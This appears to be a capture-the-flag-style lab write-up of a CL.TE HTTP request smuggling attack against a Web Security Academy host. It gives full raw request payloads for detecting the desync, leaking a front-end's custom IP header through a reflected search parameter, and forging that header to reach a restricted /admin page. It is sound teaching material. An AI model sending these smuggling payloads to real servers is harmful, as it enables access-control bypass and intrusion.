<h1>Exploiting HTTP request smuggling to reveal front-end request rewriting</h1>

In many applications, the front-end server performs some rewriting of requests before they are forwarded to the back-end server, typically by adding some additional request headers. For example, the front-end server might:

<ul>
  <li>terminate the TLS connection and add some headers describing the protocol and ciphers that were used</li>
  <li>add an X-Forwarded-For header containing the user's IP address</li>
  <li>determine the user's ID based on their session token and add a header identifying the user</li>
  <li>add some sensitive information that is of interest for other attacks.</li>
</ul>

In some situations, if your smuggled requests are missing some headers that are normally added by the front-end server, then the back-end server might not process the requests in the normal way, resulting in smuggled requests failing to have the intended effects.

There is often a simple way to reveal exactly how the front-end server is rewriting requests. To do this, you need to perform the following steps:

<ul>
  <li>Find a POST request that reflects the value of a request parameter into the application's response.</li>
  <li>Shuffle the parameters so that the reflected parameter appears last in the message body.</li>
  <li>Smuggle this request to the back-end server, followed directly by a normal request whose rewritten form you want to reveal.</li>
</ul>

In this lab environment there is an /admin endpoint with access restricted to administrators or users from 127.0.0.1. The front-end rewrites requests before sending them to the backend for processing. You must identify
how the front-end server is rewriting requests so that you may properly smuggle a GET request to /admin.

1. Prove /admin is actually restricted

<img width="1416" height="683" alt="image" src="https://github.com/user-attachments/assets/e4467cc9-fcc6-4415-b234-1303eb014b4c" />


2. Identify whether front-end is using content-length or chunked data to frame the request boundary. We can use a Timing Attack to check for CL.TE vs TE.CL


[REQUEST]

```
POST / HTTP/1.1
Host: 0a9800ef03debbee82d7842400cd0093.web-security-academy.net
Cookie: session=xwa8moa8hVMsLhmekTRs9c3Pblo8qL4F
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

3
abc
X
```

[RESPONSE]

```
HTTP/1.1 500 Internal Server Error
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 125

<html><head><title>Server Error: Proxy error</title></head><body><h1>Server Error: Communication timed out</h1></body></html>
```

This is a strong indication that the front-end prefers content-length when framing request boundaries, and the back-end prefers chunked data...which lead to the server timeout.

3. Confirm CL.TE with Differential Responses

[NORMAL REQUEST & RESPONSE]

```
POST / HTTP/1.1
Host: 0a9800ef03debbee82d7842400cd0093.web-security-academy.net
Cookie: session=xwa8moa8hVMsLhmekTRs9c3Pblo8qL4F
Content-Type: application/x-www-form-urlencoded
Content-Length: 7

foo=bar
```

```
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Set-Cookie: session=c5GIrotHoahe6RSjOQcetPbpTr2ZKbGW; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 8778
```


[CREATING A CL.TE PARSER DISSAGREEMENT - REQUEST && RESPONSE]

```
POST / HTTP/1.1
Host: 0a9800ef03debbee82d7842400cd0093.web-security-academy.net
Cookie: session=xwa8moa8hVMsLhmekTRs9c3Pblo8qL4F
Content-Type: application/x-www-form-urlencoded
Content-Length: 181
Transfer-Encoding: chunked

0

POST /fakepath6942031337.txt HTTP/1.1
Host: 0a9800ef03debbee82d7842400cd0093.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 3

x=
```

```
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Set-Cookie: session=whhqyDoM99xOLI9ed314IwrkRK0q7Kx6; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 8778
```

[RESENDING NORMAL REQUEST AFTER DESYNC - REQUEST && RESPONSE]

```
POST / HTTP/1.1
Host: 0a9800ef03debbee82d7842400cd0093.web-security-academy.net
Cookie: session=xwa8moa8hVMsLhmekTRs9c3Pblo8qL4F
Content-Type: application/x-www-form-urlencoded
Content-Length: 7

foo=bar
```

```
HTTP/1.1 404 Not Found
Content-Type: application/json; charset=utf-8
Set-Cookie: session=9zmtSbQzoAyXthjOHE3YTazhvAPyCSYG; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 11

"Not Found"
```

This confirms our CL.TE parser dissagreement is causing the smuggled request to poison the normal request, leading to a fake path and a 404 error response.

4. Now let's use the HTTP Request Smuggling to reveal how the requests are being rewritten. First we need to find a parameter that reflects our input onto the page on the web application. The **search** parameter
will work nicely.

```
POST / HTTP/1.1
Host: 0a9800ef03debbee82d7842400cd0093.web-security-academy.net
Cookie: session=Mb4nkYzetIj2yRif2lQpB5sHnuoo8Hzj
Content-Type: application/x-www-form-urlencoded
Content-Length: 47

search=searchParameterInputReflection6942031337
```

```
<section class=blog-header>
<h1>0 search results for 'searchParameterInputReflection6942031337'</h1>
<hr>
 </section>
```

5. Send the following request twice to make the server reveal it's request rewriting.

```
POST / HTTP/1.1
Host: 0a9800ef03debbee82d7842400cd0093.web-security-academy.net
Cookie: session=xwa8moa8hVMsLhmekTRs9c3Pblo8qL4F
Content-Type: application/x-www-form-urlencoded
Content-Length: 216
Transfer-Encoding: chunked

0

POST / HTTP/1.1
Host: 0a9800ef03debbee82d7842400cd0093.web-security-academy.net
Cookie: session=Mb4nkYzetIj2yRif2lQpB5sHnuoo8Hzj
Content-Type: application/x-www-form-urlencoded
Content-Length: 200

search=
```

```
<section class=blog-header>
<h1>0 search results for 'POST / HTTP/1.1
X-rMuims-Ip: REDACTED
Host: 0a9800ef03debbee82d7842400cd0093.web-security-academy.net
Cookie: session=xwa8moa8hVMsLhmekTRs9c3Pblo8qL4F
Content-Type: application/x-www-f'</h1>
<hr>
</section>
```

**We now see the Custom Header used by the front-end to identify the user's IP Address - X-rMuims-IP**

6. We can now use the custom header to properly smuggle a request to the /admin endpoint and view /admin. Send the below request twice.

```
POST / HTTP/1.1
Host: 0a9800ef03debbee82d7842400cd0093.web-security-academy.net
Cookie: session=xwa8moa8hVMsLhmekTRs9c3Pblo8qL4F
Content-Type: application/x-www-form-urlencoded
Content-Length: 189
Transfer-Encoding: chunked

0

POST /admin HTTP/1.1
Host: 0a9800ef03debbee82d7842400cd0093.web-security-academy.net
X-rMuims-Ip: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
```

<img width="1411" height="683" alt="image" src="https://github.com/user-attachments/assets/1ffdfb8f-8506-4fa1-b852-c4ff2b49e8fa" />

**We can now successfully view the /admin endpoint**

7. We can also smuggled a GET request. I used a POST request before to keep the requests as similar as possible to make sure they reached the same proxy

```
POST / HTTP/1.1
Host: 0a9800ef03debbee82d7842400cd0093.web-security-academy.net
Cookie: session=xwa8moa8hVMsLhmekTRs9c3Pblo8qL4F
Content-Type: application/x-www-form-urlencoded
Content-Length: 188
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: 0a9800ef03debbee82d7842400cd0093.web-security-academy.net
X-rMuims-Ip: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
```

<img width="1414" height="689" alt="image" src="https://github.com/user-attachments/assets/596a2fce-f917-4d5d-ac09-eb264d426983" />





